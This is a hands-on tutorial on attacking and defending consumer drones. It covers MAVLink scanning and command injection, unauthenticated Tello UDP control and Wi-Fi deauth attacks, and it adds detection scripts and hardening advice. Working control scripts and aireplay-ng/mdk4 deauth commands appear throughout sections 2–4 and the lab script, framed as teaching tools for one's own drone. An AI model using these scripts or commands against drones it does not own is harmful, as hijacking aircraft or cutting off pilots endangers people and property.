# Drone Hacking — UAV Protocol Exploitation — Lab

## Overview

Consumer drones communicate over Wi-Fi, RF, and proprietary protocols (MAVLink, DJI OcuSync, etc.). MAVLink has no default authentication, Wi-Fi-based drones are vulnerable to deauth attacks, and Tello drones accept commands over plain UDP. All labs against **your own drone** — most can use simulators without physical hardware.

---

## 1. Drone Communication Protocols

| Protocol | Frequency | Range | Authentication | Used By |
|---|---|---|---|---|
| **MAVLink v1/v2** | Over serial/UDP/TCP | Depends | None by default (v2 supports signing) | Pixhawk, ArduPilot, PX4 |
| **DJI SDK (Tello)** | 2.4 GHz Wi-Fi | ~100m | None (plain UDP) | DJI Tello, Ryze Tello |
| **DJI OcuSync 2/3** | 2.4/5.8 GHz | 1-10km | Proprietary encryption | DJI Mavic, Phantom, Mini |
| **ExpressLRS** | 2.4 GHz / 900 MHz | 1-30km | Binding phrase (not full auth) | DIY FPV drones |
| **Crossfire** | 900 MHz | 10-40km | CRC only | FPV long-range |
| **Wi-Fi (FPV feed)** | 2.4/5 GHz | 100m-1km | WPA2 (sometimes open) | DJI, Parrot, most consumer |

### MAVLink Common Messages

```
HEARTBEAT (0)            — System status, type, autopilot firmware
SYS_STATUS (1)           — Battery, sensors, CPU load
GPS_RAW_INT (24)         — GPS coordinates
ATTITUDE (30)            — Roll/pitch/yaw
GLOBAL_POSITION_INT (33) — Lat/lon/alt
COMMAND_LONG (76)        — Send commands (takeoff, land, arm, etc.)
COMMAND_INT (75)         — Command with coordinates
MISSION_ITEM (39)        — Waypoint definition
PARAM_REQUEST_LIST (21)  — Request all parameters
PARAM_SET (23)           — Change a parameter
```

### MAVLink Commands (CMD)

```
MAV_CMD_NAV_TAKEOFF (22)           — Arm and take off
MAV_CMD_NAV_LAND (21)              — Land immediately
MAV_CMD_NAV_RETURN_TO_LAUNCH (20)  — Return to home
MAV_CMD_DO_SET_SERVO (183)         — Move a servo
MAV_CMD_COMPONENT_ARM_DISARM (400) — Arm or disarm motors
MAV_CMD_MISSION_START (300)        — Start autonomous mission
MAV_CMD_DO_CHANGE_SPEED (178)      — Change flight speed
MAV_CMD_DO_SET_ROI (201)           — Point camera at location
```

---

## 2. MAVLink Exploitation with PyMAVLink

```bash
# Install
pip install pymavlink

# MAVProxy — ground control station proxy (intercept/modify telemetry)
pip install MAVProxy
```

### Scan for MAVLink on local network

```python
#!/usr/bin/env python3
"""mavlink_scan.py — Find MAVLink devices on the local network"""
from pymavlink import mavutil
import sys

def scan(subnet="192.168.1"):
    """Scan for MAVLink heartbeats on UDP port 14550"""
    for i in range(1, 255):
        ip = f"{subnet}.{i}"
        try:
            conn = mavutil.mavlink_connection(f'udpin:{ip}:14550')
            msg = conn.recv_match(type='HEARTBEAT', blocking=True, timeout=1)
            if msg:
                mav_type = mavutil.mavlink.enums['MAV_TYPE'][msg.type].description
                autopilot = mavutil.mavlink.enums['MAV_AUTOPILOT'][msg.autopilot].description
                print(f"[+] {ip}:14550  SysID={msg.get_srcSystem()}  Type={mav_type}  AP={autopilot}")
            conn.close()
        except:
            pass

if __name__ == "__main__":
    scan(sys.argv[1] if len(sys.argv) > 1 else "192.168.1")
```

### Connect and listen to telemetry

```python
#!/usr/bin/env python3
"""mavlink_listen.py — Connect and display drone telemetry"""
from pymavlink import mavutil
import time

# Connect to drone (UDP out = send, UDP in = receive)
# For a real Pixhawk over serial: /dev/ttyACM0,115200
# For SITL simulator: tcp:127.0.0.1:5760
conn = mavutil.mavlink_connection('udpin:127.0.0.1:14550')

print("Waiting for heartbeat...")
conn.wait_heartbeat()
print(f"Connected: System {conn.target_system}, Component {conn.target_component}")

# Read messages in a loop
while True:
    msg = conn.recv_match(blocking=True)
    if msg:
        t = msg.get_type()
        if t == 'GLOBAL_POSITION_INT':
            lat = msg.lat / 1e7
            lon = msg.lon / 1e7
            alt = msg.relative_alt / 1000.0
            print(f"Position: {lat:.6f}, {lon:.6f}, Alt: {alt:.1f}m")
        elif t == 'ATTITUDE':
            print(f"Roll: {msg.roll:.1f} Pitch: {msg.pitch:.1f} Yaw: {msg.yaw:.1f}")
        elif t == 'BATTERY_STATUS':
            print(f"Battery: {(msg.voltages[0]/1000.0):.1f}V")
        elif t == 'SYS_STATUS':
            print(f"Battery remaining: {msg.battery_remaining}%")
```

### Control a drone via MAVLink

```python
#!/usr/bin/env python3
"""mavlink_control.py — Send commands to a MAVLink drone
ONLY USE ON YOUR OWN DRONE IN A SAFE ENVIRONMENT"""
from pymavlink import mavutil
import time, sys

conn = mavutil.mavlink_connection(sys.argv[1] if len(sys.argv) > 1 else 'udpin:127.0.0.1:14550')
conn.wait_heartbeat()
print("Connected")

def arm():
    """Arm the drone motors"""
    conn.mav.command_long_send(
        conn.target_system, conn.target_component,
        mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM,
        0, 1, 0, 0, 0, 0, 0, 0)
    print("Armed")

def disarm():
    """Disarm (emergency stop)"""
    conn.mav.command_long_send(
        conn.target_system, conn.target_component,
        mavutil.mavlink.MAV_CMD_COMPONENT_ARM_DISARM,
        0, 0, 0, 0, 0, 0, 0, 0)
    print("Disarmed")

def takeoff(altitude=10):
    """Command takeoff"""
    conn.mav.command_long_send(
        conn.target_system, conn.target_component,
        mavutil.mavlink.MAV_CMD_NAV_TAKEOFF,
        0, 0, 0, 0, 0, 0, 0, altitude)
    print(f"Takeoff to {altitude}m")

def land():
    """Land immediately at current position"""
    conn.mav.command_long_send(
        conn.target_system, conn.target_component,
        mavutil.mavlink.MAV_CMD_NAV_LAND,
        0, 0, 0, 0, 0, 0, 0, 0)
    print("Landing")

def rtl():
    """Return to launch (home)"""
    conn.mav.command_long_send(
        conn.target_system, conn.target_component,
        mavutil.mavlink.MAV_CMD_NAV_RETURN_TO_LAUNCH,
        0, 0, 0, 0, 0, 0, 0, 0)
    print("Returning to launch")

def set_mode(mode):
    """Set flight mode (GUIDED, AUTO, LOITER, RTL, LAND, STABILIZE, etc.)"""
    mode_id = conn.mode_mapping()[mode]
    conn.mav.set_mode_send(
        conn.target_system,
        mavutil.mavlink.MAV_MODE_FLAG_CUSTOM_MODE_ENABLED,
        mode_id)
    print(f"Mode: {mode}")

def goto(lat, lon, alt=10):
    """Fly to GPS coordinates"""
    conn.mav.set_position_target_global_int_send(
        0,  # time_boot_ms
        conn.target_system, conn.target_component,
        mavutil.mavlink.MAV_FRAME_GLOBAL_RELATIVE_ALT_INT,
        0b0000111111111000,  # type_mask (only position)
        int(lat * 1e7), int(lon * 1e7), alt,
        0, 0, 0,  # velocity
        0, 0, 0,  # acceleration
        0, 0)     # yaw
    print(f"Going to {lat}, {lon} at {alt}m")

# Usage: set_mode('GUIDED'), arm(), takeoff(5), goto(37.7749, -122.4194, 30), land()
```

### MAVProxy — intercept and modify telemetry

```bash
# MAVProxy sits between GCS and drone — can modify messages in transit
mavproxy.py --master=/dev/ttyACM0,115200 --out=udp:127.0.0.1:14550

# Commands in MAVProxy console:
# status         — show vehicle status
# param show *   — show all parameters
# mode GUIDED    — change mode
# arm throttle   — arm
# takeoff 5      — takeoff to 5 meters
# land           — land
```

---

## 3. DJI Tello — UDP Command Hijacking

The DJI/Ryze Tello connects over Wi-Fi with NO encryption. All commands are plain text over UDP port 8889.

```python
#!/usr/bin/env python3
"""tello_control.py — Direct UDP control of DJI Tello drone
ONLY USE ON YOUR OWN DRONE"""
import socket
import time

TELLO_IP = "192.168.10.1"
TELLO_PORT = 8889
TELLO_COMMAND_PORT = 8889
TELLO_STATE_PORT = 8890  # Tello sends state info to this port

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.bind(('', 8889))
sock.settimeout(5)

def send(cmd):
    """Send command to Tello and get response"""
    sock.sendto(cmd.encode(), (TELLO_IP, TELLO_PORT))
    try:
        data, _ = sock.recvfrom(1024)
        return data.decode().strip()
    except socket.timeout:
        return "No response"

# Connection sequence
print(send("command"))        # Enter SDK mode — required first
print(send("battery?"))      # Check battery level
print(send("takeoff"))       # Take off
time.sleep(5)
print(send("up 50"))         # Fly up 50cm
print(send("forward 100"))   # Fly forward 100cm
print(send("cw 90"))         # Rotate 90 degrees clockwise
print(send("flip f"))        # Flip forward (battery must be > 50%)
print(send("land"))          # Land

# Tello SDK commands reference:
# command           — Enter SDK mode
# takeoff           — Take off
# land              — Land
# streamon          — Enable video stream
# streamoff         — Disable video stream
# emergency         — Stop all motors immediately
# up/down X         — Move X cm (20-500)
# left/right X      — Move X cm (20-500)
# forward/back X    — Move X cm (20-500)
# cw/ccw X          — Rotate X degrees (1-360)
# flip [l/r/f/b]    — Flip in direction
# go X Y Z S        — Fly to X,Y,Z at speed S
# speed X           — Set speed (10-100 cm/s)
# rc A B C D        — Raw RC control (-100 to 100)
# wifi SSID PASS    — Change Wi-Fi credentials
# battery?          — Battery percentage
# speed?            — Current speed
# time?             — Flight time
# height?           — Height in cm
# temp?             — Temperature
# attitude?         — IMU attitude data
# baro?             — Barometer
# acceleration?     — Acceleration
# tof?              — Time of flight sensor
# sn?               — Serial number
```

### Tello state listener

```python
#!/usr/bin/env python3
"""tello_state.py — Listen to Tello state telemetry on port 8890"""
import socket

state_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
state_sock.bind(('0.0.0.0', 8890))

print("Listening for Tello state...")
while True:
    data, addr = state_sock.recvfrom(1024)
    fields = data.decode().strip().split(';')
    for f in fields:
        if ':' in f:
            key, val = f.split(':', 1)
            if key in ['mid', 'x', 'y', 'z', 'mpry', 'pitch', 'roll', 'yaw', 'bat', 'tof', 'h']:
                print(f"  {key}={val}", end="")
    print()
```

---

## 4. Wi-Fi Deauth Attack on Drones

Consumer drones (DJI Spark, Mavic, Parrot) use Wi-Fi for control/video. Deauth disconnects the pilot.

```bash
# Set wireless adapter to monitor mode
sudo ip link set wlan0 down
sudo iw dev wlan0 set type monitor
sudo ip link set wlan0 up
# Or with airmon-ng:
sudo airmon-ng start wlan0

# Scan for drone Wi-Fi networks
sudo airodump-ng wlan0
# Look for SSIDs like: DJI-XXXXX, Spark-RC-XXXXX, Mavic-XXXXX, TELLO-XXXXX

# Target the drone's network
# Deauth attack — disconnect pilot from drone
sudo aireplay-ng -0 10 -a DRONE_BSSID -c PILOT_STATION_MAC wlan0

# Broadcast deauth (disconnect ALL clients from drone's AP)
sudo aireplay-ng -0 10 -a DRONE_BSSID wlan0

# Drone behavior on signal loss (varies by model and settings):
# - Hover in place (waiting for reconnection, 3-30 seconds)
# - Return to Home (RTH) — if GPS lock is present
# - Auto-land — if GPS is lost
# - Some models: hover until battery critical, then land
```

### Deauth with mdk4 or mdk3

```bash
# Faster, more aggressive deauth
sudo apt install -y mdk4
sudo mdk4 wlan0 d -c CHANNEL
```

---

## 5. Drone Detection

### Passive detection — Wi-Fi and RF scanning

```bash
# Scan for drone Wi-Fi beacon frames
sudo airodump-ng wlan0 --manufacturer | grep -i "DJI\|Parrot\|Autel\|Hubsan\|Yuneec"

# Passive drone detection toolkit
git clone https://github.com/snstac/droneID.git
cd droneID
pip install -r requirements.txt

# Detect drones by their Remote ID broadcasts (US/EU regulation, 2023+)
# Remote ID broadcasts over Wi-Fi (IEEE 802.11) or Bluetooth
# Contains: drone position, pilot position, serial number, drone ID

# Scan for Remote ID broadcasts
python3 remoteid_scanner.py --interface wlan0
```

### Drone detection via MAVLink heartbeat

```python
#!/usr/bin/env python3
"""Detect nearby MAVLink drones by listening for heartbeats"""
from pymavlink import mavutil
import socket

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(('', 14550))
sock.settimeout(60)

print("Listening for MAVLink broadcasts on port 14550...")
try:
    while True:
        data, addr = sock.recvfrom(1024)
        if len(data) > 2 and data[0] == 0xFD:  # MAVLink v2 magic byte
            print(f"[!] MAVLink traffic from {addr[0]}:{addr[1]} ({len(data)} bytes)")
            print(f"    Raw: {data[:30].hex()}")
except socket.timeout:
    print("No MAVLink traffic detected in 60s")
```

### SDR-based drone detection

```bash
# Using an RTL-SDR ($20 USB dongle) to detect drone video signals
# DJI OcuSync uses OFDM with specific bandwidth signatures

# Scan for strong 2.4 GHz signals (FPV video)
rtl_power -f 2400M:2483M:1M -g 20 -i 10 -e 1m drone_scan.csv
# Plot and look for wide bandwidth signals (typical of FPV video)

# rtl_433 can detect some drone telemetry on 433/868/915 MHz ISM bands
rtl_433 -f 433920000
```

---

## 6. Lab Script

```bash
#!/bin/bash
# Drone hacking lab — MAVLink / Tello / Wi-Fi deauth

echo "========================================="
echo "Drone Hacking Lab"
echo "========================================="
echo "WARNING: Only test on YOUR OWN drone!"
echo "         Intercepting signals is illegal without consent."
echo ""

# 1. Install tools
echo "[1] Installing drone tools..."
pip install pymavlink dronekit 2>/dev/null | tail -1

# 2. Check for MAVLink SITL
echo -e "\n[2] MAVLink SITL (Software In The Loop) simulator..."
SITL_DIR="$HOME/ardupilot"
if [ -d "$SITL_DIR" ]; then
    echo "  ArduPilot SITL found: $SITL_DIR"
    echo "  Start with: sim_vehicle.py -v ArduCopter --console --map"
else
    echo "  Install ArduPilot SITL for safe practice:"
    echo "    git clone https://github.com/ArduPilot/ardupilot.git"
    echo "    cd ardupilot && git submodule update --init"
    echo "    Tools/environment_install/install-prereqs-ubuntu.sh -y"
    echo "    ./waf configure --board sitl && ./waf copter"
    echo "    sim_vehicle.py -v ArduCopter --console --map"
fi

# 3. Scan for MAVLink traffic
echo -e "\n[3] Scanning for MAVLink on port 14550..."
python3 -c "
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
s.settimeout(3)
try:
    s.bind(('', 14550))
    data, addr = s.recvfrom(1024)
    print(f'  MAVLink traffic from {addr}')
except socket.timeout:
    print('  No MAVLink traffic — start SITL to test')
s.close()
" 2>/dev/null

# 4. Tello commands reference
echo -e "\n[4] DJI Tello SDK commands (plain UDP, no encryption):"
echo "  Connect to Tello Wi-Fi first (SSID: TELLO-XXXXX)"
echo "  echo 'command' | nc -u 192.168.10.1 8889"
echo "  echo 'takeoff' | nc -u 192.168.10.1 8889"
echo "  echo 'battery?' | nc -u 192.168.10.1 8889"
echo "  echo 'land' | nc -u 192.168.10.1 8889"
echo "  echo 'emergency' | nc -u 192.168.10.1 8889"

# 5. Wi-Fi attack reference
echo -e "\n[5] Wi-Fi deauth on drones (your own only):"
echo "  sudo airmon-ng start wlan0"
echo "  sudo airodump-ng wlan0mon  # Find drone BSSID"
echo "  sudo aireplay-ng -0 10 -a DRONE_BSSID wlan0mon"

# 6. Defense
echo -e "\n[6] Defense for your own drone:"
echo "  MAVLink v2:      Enable message signing (SECURE_COMMAND parameter)"
echo "  Telemetry link:  Use encrypted link (OcuSync, ExpressLRS binding phrase)"
echo "  Failsafe:        Set to RTH (not Hover) on signal loss"
echo "  Geofence:        Set max altitude and radius"
echo "  Firmware:        Keep updated (DJI patches GPS spoof detection)"
echo "  Remote ID:       Enabled (helps law enforcement identify rogue drones)"

echo -e "\n[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `pymavlink` / `MAVProxy` | MAVLink protocol library and proxy |
| `dronekit-python` | High-level drone control API |
| `Mission Planner` / `QGroundControl` | Ground control stations (GCS) |
| `ArduPilot SITL` | Software-in-the-loop simulator (safe practice) |
| `aircrack-ng` | Wi-Fi deauth attack on drones |
| `wireshark` | Analyze MAVLink and DJI protocol captures |
| `rtl-sdr` / `rtl_433` | Passive drone detection via RF |

---

## Legal & Security Notes

- **Intercepting drone communications** without the owner's consent is illegal (Wiretap Act / equivalent)
- **GPS spoofing** is illegal — interferes with GPS, which is critical infrastructure
- **RF jamming** is illegal in virtually all countries. Even discussing it with specifics is problematic — this guide does NOT include jamming.
- **MAVLink has no default authentication** — any device on the network can send any command. Enable MAVLink 2 signing in your flight controller.
- **Most consumer drones have failsafes** — they land or RTH when control is lost. This is a safety feature, not a bug.
- **Tello is intentionally open** — it's an educational drone with no security. Don't assume other DJI drones are the same.
- After this lab: configure MAVLink 2 signing on your Pixhawk to understand how simple authentication can prevent entire classes of attacks
